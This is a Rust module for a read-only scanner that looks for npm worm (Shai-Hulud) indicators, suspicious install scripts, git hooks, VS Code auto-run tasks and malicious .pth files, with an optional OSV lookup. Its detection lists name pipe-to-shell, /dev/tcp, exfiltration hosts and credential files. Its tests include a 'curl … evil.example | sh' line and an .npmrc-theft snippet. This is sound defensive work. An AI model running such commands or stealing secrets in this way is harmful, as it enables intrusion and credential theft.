//! Malware-indicator scan for dependencies and projects. Read-only.
//!
//! Offline checks are heuristics plus known indicators of compromise (IOCs) from real npm worm
//! campaigns. `--online` additionally checks every installed package version against the OSV
//! database, which lists known-malicious packages (MAL-* advisories).

use crate::detect::{classify, Kind};
use crate::npm::{packages, Package};
use crate::util::{check_stop, stop_requested, Job};
use std::sync::atomic::{AtomicUsize, Ordering};
use anyhow::{Context, Result};
use rayon::prelude::*;
use serde::Serialize;
use serde_json::{json, Value};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    High,
    Medium,
    Info,
}

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub severity: Severity,
    pub path: PathBuf,
    pub title: String,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct SecurityReport {
    pub npm_packages: usize,
    pub npm_unique: usize,
    pub pypi_packages: usize,
    pub crates: usize,
    pub npm_with_install_scripts: usize,
    pub online: bool,
    pub osv_queries: usize,
    pub vulnerable_versions: usize,
    pub findings: Vec<Finding>,
}

impl SecurityReport {
    pub fn count(&self, s: Severity) -> usize {
        self.findings.iter().filter(|f| f.severity == s).count()
    }
}

const EXEC: [&str; 10] = [
    "| sh", "|sh", "| bash", "|bash", "/dev/tcp/", "base64 -d", "base64 --decode", "powershell -e",
    "eval(atob(", "eval(buffer.from(",
];
const EXFIL: [&str; 9] = [
    "webhook.site", "discord.com/api/webhooks", "discordapp.com/api/webhooks", "api.telegram.org",
    "pastebin.com", "transfer.sh", "ngrok.io", "interact.sh", "burpcollaborator",
];
const SECRETS: [&str; 9] = [
    ".ssh/id_", ".aws/credentials", ".npmrc", "npm_token", "trufflehog", "/etc/passwd", "login.keychain",
    "wallet.dat", "github_token",
];
const NETWORK: [&str; 6] = ["https.request", "http.request", "fetch(", "axios", "curl ", "wget "];

/// Indicators found in a piece of script text. Each indicator alone is common in benign code
/// (e.g. installers download binaries), so callers combine them before reporting.
pub fn indicators(text: &str) -> Vec<String> {
    let t = text.to_lowercase();
    let mut hits = Vec::new();
    for (group, needles) in [("exec", &EXEC[..]), ("exfil", &EXFIL[..]), ("secrets", &SECRETS[..])] {
        for n in needles {
            if t.contains(n) {
                hits.push(format!("{group}:{n}"));
            }
        }
    }
    if NETWORK.iter().any(|n| t.contains(n)) {
        hits.push("network".into());
    }
    if t.matches("_0x").count() > 200 {
        hits.push("obfuscated (_0x identifiers)".into());
    }
    hits
}

fn suspicious(hits: &[String]) -> bool {
    let has = |p: &str| hits.iter().any(|h| h.starts_with(p));
    has("exec") || has("exfil") || has("obfuscated") || (has("secrets") && has("network"))
}

/// Files dropped by the Shai-Hulud npm worms (Sep & Nov 2025).
const IOC_PACKAGE_FILES: [&str; 2] = ["setup_bun.js", "bun_environment.js"];
const IOC_PROJECT_FILES: [&str; 3] = ["truffleSecrets.json", "actionsSecrets.json", "shai-hulud-workflow.yml"];

fn check_package(pkg: &Package, out: &mut Vec<Finding>) {
    let id = format!("{}@{}", pkg.name, pkg.version);
    for f in IOC_PACKAGE_FILES {
        if pkg.dir.join(f).exists() {
            out.push(Finding {
                severity: Severity::High,
                path: pkg.dir.clone(),
                title: format!("{id} contains {f}"),
                detail: "file name used by the Shai-Hulud 2.0 credential-stealing worm".into(),
            });
        }
    }
    for (hook, cmd) in &pkg.install_scripts {
        let mut hits = indicators(cmd);
        // `node foo.js` / `sh foo.sh`: inspect the file the hook actually runs.
        let mut words = cmd.split_whitespace();
        if let (Some(runner), Some(file)) = (words.next(), words.next()) {
            if matches!(runner, "node" | "sh" | "bash") {
                let p = pkg.dir.join(file);
                if let Ok(md) = std::fs::metadata(&p) {
                    if md.len() < 10 * 1024 * 1024 {
                        if let Ok(bytes) = std::fs::read(&p) {
                            hits.extend(indicators(&String::from_utf8_lossy(&bytes)));
                        }
                    }
                }
            }
        }
        if hits.iter().any(|h| h.contains("trufflehog")) {
            out.push(Finding {
                severity: Severity::High,
                path: pkg.dir.clone(),
                title: format!("{id} {hook} script references trufflehog"),
                detail: "install-time secret scanning is the Shai-Hulud worm's signature".into(),
            });
        } else if suspicious(&hits) {
            out.push(Finding {
                severity: Severity::Medium,
                path: pkg.dir.clone(),
                title: format!("{id} has a suspicious {hook} script"),
                detail: format!("`{}` — indicators: {}", truncate(cmd, 80), hits.join(", ")),
            });
        }
    }
}

fn truncate(s: &str, n: usize) -> String {
    if s.chars().count() <= n {
        s.to_string()
    } else {
        format!("{}…", s.chars().take(n).collect::<String>())
    }
}

fn check_project(dir: &Path, out: &mut Vec<Finding>) {
    for f in IOC_PROJECT_FILES {
        if dir.join(f).exists() {
            out.push(Finding {
                severity: Severity::High,
                path: dir.join(f),
                title: format!("{f} present"),
                detail: "file name produced by the Shai-Hulud worm (stolen secrets / malicious workflow)".into(),
            });
        }
    }
    let wf = dir.join(".github").join("workflows");
    if let Ok(rd) = std::fs::read_dir(&wf) {
        for e in rd.flatten() {
            let p = e.path();
            let text = std::fs::read_to_string(&p).unwrap_or_default().to_lowercase();
            let name = e.file_name().to_string_lossy().to_lowercase();
            if name.contains("shai-hulud") || text.contains("sha1hulud") || text.contains("shai-hulud") {
                out.push(Finding {
                    severity: Severity::High,
                    path: p,
                    title: "GitHub workflow matches Shai-Hulud worm".into(),
                    detail: "the worm installs workflows that exfiltrate repo secrets; check git log for who added it".into(),
                });
            }
        }
    }
    let tasks = dir.join(".vscode").join("tasks.json");
    if let Ok(text) = std::fs::read_to_string(&tasks) {
        if text.contains("folderOpen") {
            out.push(Finding {
                severity: Severity::Medium,
                path: tasks,
                title: "VS Code task runs automatically when the folder is opened".into(),
                detail: "`runOn: folderOpen` is used by fake-job-interview malware; make sure you know what it runs".into(),
            });
        }
    }
    if let Some(pkg) = crate::npm::read_package(dir, true) {
        for (hook, cmd) in &pkg.install_scripts {
            let hits = indicators(cmd);
            if suspicious(&hits) {
                out.push(Finding {
                    severity: Severity::Medium,
                    path: dir.join("package.json"),
                    title: format!("project {hook} script looks suspicious"),
                    detail: format!("`{}` — {}", truncate(cmd, 80), hits.join(", ")),
                });
            }
        }
    }
    let hooks = dir.join(".git").join("hooks");
    if let Ok(rd) = std::fs::read_dir(&hooks) {
        let mut names = Vec::new();
        for e in rd.flatten() {
            let name = e.file_name().to_string_lossy().to_string();
            if name.ends_with(".sample") {
                continue;
            }
            let text = std::fs::read_to_string(e.path()).unwrap_or_default();
            let hits = indicators(&text);
            if suspicious(&hits) {
                out.push(Finding {
                    severity: Severity::Medium,
                    path: e.path(),
                    title: format!("git hook `{name}` looks suspicious"),
                    detail: hits.join(", "),
                });
            }
            names.push(name);
        }
        if !names.is_empty() {
            names.sort();
            out.push(Finding {
                severity: Severity::Info,
                path: hooks,
                title: format!("{} git hooks run on git operations", names.len()),
                detail: format!("{} — fine if you installed them (husky/lefthook/pre-commit)", names.join(", ")),
            });
        }
    }
}

fn check_venv(venv: &Path, out: &mut Vec<Finding>, pypi: &mut BTreeSet<(String, String)>) {
    let Ok(lib) = std::fs::read_dir(venv.join("lib")) else { return };
    for py in lib.flatten() {
        let sp = py.path().join("site-packages");
        let Ok(rd) = std::fs::read_dir(&sp) else { continue };
        for e in rd.flatten() {
            let name = e.file_name().to_string_lossy().to_string();
            if let Some(stem) = name.strip_suffix(".dist-info") {
                if let Some((n, v)) = stem.rsplit_once('-') {
                    pypi.insert((n.to_string(), v.to_string()));
                }
            }
            // .pth files shipped by well-known tools (coverage hooks, virtualenv, setuptools shims).
            const KNOWN_PTH: [&str; 6] = ["coverage", "pytest-cov", "coloredlogs", "distutils-precedence", "_virtualenv", "matplotlib"];
            if name.ends_with(".pth") && !KNOWN_PTH.iter().any(|k| name.contains(k)) {
                let text = std::fs::read_to_string(e.path()).unwrap_or_default();
                let code: String = text.lines().filter(|l| l.starts_with("import")).collect::<Vec<_>>().join("\n");
                let lc = code.to_lowercase();
                let bad = ["exec(", "b64decode", "base64", "subprocess", "urllib", "socket", "compile("];
                let hits: Vec<&str> = bad.into_iter().filter(|b| lc.contains(b)).collect();
                if !hits.is_empty() {
                    out.push(Finding {
                        severity: Severity::Medium,
                        path: e.path(),
                        title: "Python .pth file runs code at every interpreter start".into(),
                        detail: format!("contains {}", hits.join(", ")),
                    });
                }
            }
        }
    }
}

fn cargo_lock_packages(path: &Path, out: &mut BTreeSet<(String, String)>) {
    let Ok(text) = std::fs::read_to_string(path) else { return };
    let mut name = None;
    for line in text.lines() {
        if let Some(n) = line.strip_prefix("name = ") {
            name = Some(n.trim_matches('"').to_string());
        } else if let (Some(v), Some(n)) = (line.strip_prefix("version = "), name.take()) {
            out.insert((n, v.trim_matches('"').to_string()));
        }
    }
}

/// Read-only malware-indicator scan of `root`.
pub fn scan(root: &Path, online: bool, progress: &(dyn Fn(String) + Sync)) -> Result<SecurityReport> {
    let root = root.canonicalize()?;
    progress(format!("Security scan of {} (read-only)...", root.display()));
    let mut node_modules = Vec::new();
    let mut venvs = Vec::new();
    let mut project_dirs = Vec::new();
    let mut cargo_locks = Vec::new();
    let home = crate::util::home().canonicalize().unwrap_or_else(|_| crate::util::home());
    let mut walker = WalkDir::new(&root).follow_links(false).same_file_system(true).into_iter();
    let mut seen = 0usize;
    while let Some(entry) = walker.next() {
        let Ok(entry) = entry else { continue };
        seen += 1;
        if seen % 5000 == 0 {
            check_stop(Job::Security)?;
            progress(format!("Looked through {seen} files and folders"));
        }
        let path = entry.path();
        if entry.file_type().is_file() && entry.file_name() == "Cargo.lock" {
            cargo_locks.push(path.to_path_buf());
        }
        if !entry.file_type().is_dir() {
            continue;
        }
        if entry.file_name() == ".git" || (entry.depth() > 0 && crate::scope::prune(path, &home).is_some()) {
            walker.skip_current_dir();
            continue;
        }
        if let Some(det) = classify(path) {
            match det.kind {
                Kind::NodeModules => node_modules.push(path.to_path_buf()),
                Kind::PythonVenv => venvs.push(path.to_path_buf()),
                _ => {}
            }
            walker.skip_current_dir();
            continue;
        }
        project_dirs.push(path.to_path_buf());
    }
    progress(format!("Checking {} node_modules, {} venvs, {} folders", node_modules.len(), venvs.len(), project_dirs.len()));

    check_stop(Job::Security)?;
    let done = AtomicUsize::new(0);
    let total = project_dirs.len() + node_modules.len();
    let tick = |what: &str| {
        let n = done.fetch_add(1, Ordering::Relaxed) + 1;
        if n % 200 == 0 || n == total {
            progress(format!("Checking {what} {n}/{total}"));
        }
    };
    let mut findings: Vec<Finding> = project_dirs
        .par_iter()
        .filter(|_| !stop_requested(Job::Security))
        .inspect(|_| tick("folders and node_modules"))
        .flat_map_iter(|d| {
            let mut f = Vec::new();
            check_project(d, &mut f);
            f
        })
        .collect();

    let per_nm: Vec<(Vec<Finding>, Vec<(String, String, PathBuf)>, usize)> = node_modules
        .par_iter()
        .filter(|_| !stop_requested(Job::Security))
        .inspect(|_| tick("folders and node_modules"))
        .map(|nm| {
            let pkgs = packages(nm);
            let mut f = Vec::new();
            let mut ids = Vec::new();
            let mut scripted = 0;
            for p in &pkgs {
                if !p.install_scripts.is_empty() {
                    scripted += 1;
                }
                check_package(p, &mut f);
                ids.push((p.name.clone(), p.version.clone(), p.dir.clone()));
            }
            (f, ids, scripted)
        })
        .collect();
    check_stop(Job::Security)?;
    let mut npm_ids: BTreeMap<(String, String), PathBuf> = BTreeMap::new();
    let mut scripted_total = 0;
    let mut pkg_total = 0;
    for (f, ids, s) in per_nm {
        findings.extend(f);
        scripted_total += s;
        pkg_total += ids.len();
        for (n, v, d) in ids {
            npm_ids.entry((n, v)).or_insert(d);
        }
    }

    let mut pypi = BTreeSet::new();
    for v in &venvs {
        check_venv(v, &mut findings, &mut pypi);
    }
    let mut crates = BTreeSet::new();
    for l in &cargo_locks {
        cargo_lock_packages(l, &mut crates);
    }

    let mut report = SecurityReport {
        npm_packages: pkg_total,
        npm_unique: npm_ids.len(),
        pypi_packages: pypi.len(),
        crates: crates.len(),
        npm_with_install_scripts: scripted_total,
        online,
        osv_queries: 0,
        vulnerable_versions: 0,
        findings: vec![],
    };

    if online {
        let mut queries: Vec<(String, String, String)> = Vec::new();
        queries.extend(npm_ids.keys().map(|(n, v)| ("npm".to_string(), n.clone(), v.clone())));
        queries.extend(pypi.iter().map(|(n, v)| ("PyPI".to_string(), n.clone(), v.clone())));
        queries.extend(crates.iter().map(|(n, v)| ("crates.io".to_string(), n.clone(), v.clone())));
        progress(format!("Sending {} package name+version pairs (no code, no file paths) to api.osv.dev...", queries.len()));
        report.osv_queries = queries.len();
        // An unreachable OSV must not throw away the offline findings already collected.
        let (malicious, vulnerable) = match osv_check(&queries) {
            Ok(r) => r,
            Err(e) => {
                findings.push(Finding {
                    severity: Severity::Info,
                    path: PathBuf::from("api.osv.dev"),
                    title: "Online advisory check didn't run".into(),
                    detail: format!("{e:#}. The offline checks above still ran; try again with a connection."),
                });
                (Vec::new(), 0)
            }
        };
        for (eco, n, v, ids) in &malicious {
            let path = if eco == "npm" { npm_ids.get(&(n.clone(), v.clone())).cloned() } else { None };
            findings.push(Finding {
                severity: Severity::High,
                path: path.unwrap_or_else(|| PathBuf::from(format!("{eco}:{n}"))),
                title: format!("{eco} package {n}@{v} is KNOWN MALICIOUS"),
                detail: format!("OSV advisories: {}", ids.join(", ")),
            });
        }
        report.vulnerable_versions = vulnerable;
    }

    findings.sort_by(|a, b| a.severity.cmp(&b.severity).then(a.path.cmp(&b.path)));
    report.findings = findings;
    Ok(report)
}

pub const HIGH_ADVICE: &str = "Don't run installs or builds in affected projects. Rotate npm, GitHub and cloud tokens \
     used on this machine, check GitHub for unknown repos/workflows, then remove the package and pin a clean version.";

/// Returns (malicious matches, count of vulnerable versions).
fn osv_check(queries: &[(String, String, String)]) -> Result<(Vec<(String, String, String, Vec<String>)>, usize)> {
    let agent = ureq::AgentBuilder::new().timeout(std::time::Duration::from_secs(60)).build();
    let mut malicious = Vec::new();
    let mut vulnerable = 0;
    for chunk in queries.chunks(1000) {
        let body = json!({
            "queries": chunk.iter().map(|(eco, n, v)| json!({"package": {"name": n, "ecosystem": eco}, "version": v})).collect::<Vec<_>>()
        });
        let resp: Value = agent
            .post("https://api.osv.dev/v1/querybatch")
            .send_json(body)
            .context("OSV request failed")?
            .into_json()?;
        let results = resp.get("results").and_then(Value::as_array).cloned().unwrap_or_default();
        for (q, r) in chunk.iter().zip(results) {
            let ids: Vec<String> = r
                .get("vulns")
                .and_then(Value::as_array)
                .map(|v| v.iter().filter_map(|x| x.get("id").and_then(Value::as_str).map(String::from)).collect())
                .unwrap_or_default();
            let mal: Vec<String> = ids.iter().filter(|i| i.starts_with("MAL-")).cloned().collect();
            if !mal.is_empty() {
                malicious.push((q.0.clone(), q.1.clone(), q.2.clone(), mal));
            } else if !ids.is_empty() {
                vulnerable += 1;
            }
        }
    }
    Ok((malicious, vulnerable))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn benign_installer_not_flagged() {
        // Typical binary-downloading postinstall (esbuild-style): network alone is fine.
        let hits = indicators("const https = require('https'); https.request(url, res => {...})");
        assert!(!suspicious(&hits));
    }

    #[test]
    fn curl_pipe_sh_flagged() {
        assert!(suspicious(&indicators("curl -s http://evil.example/x | sh")));
    }

    #[test]
    fn secret_theft_flagged() {
        let hits = indicators("fs.readFileSync(home + '/.npmrc'); fetch('https://x', {body})");
        assert!(suspicious(&hits));
    }
}
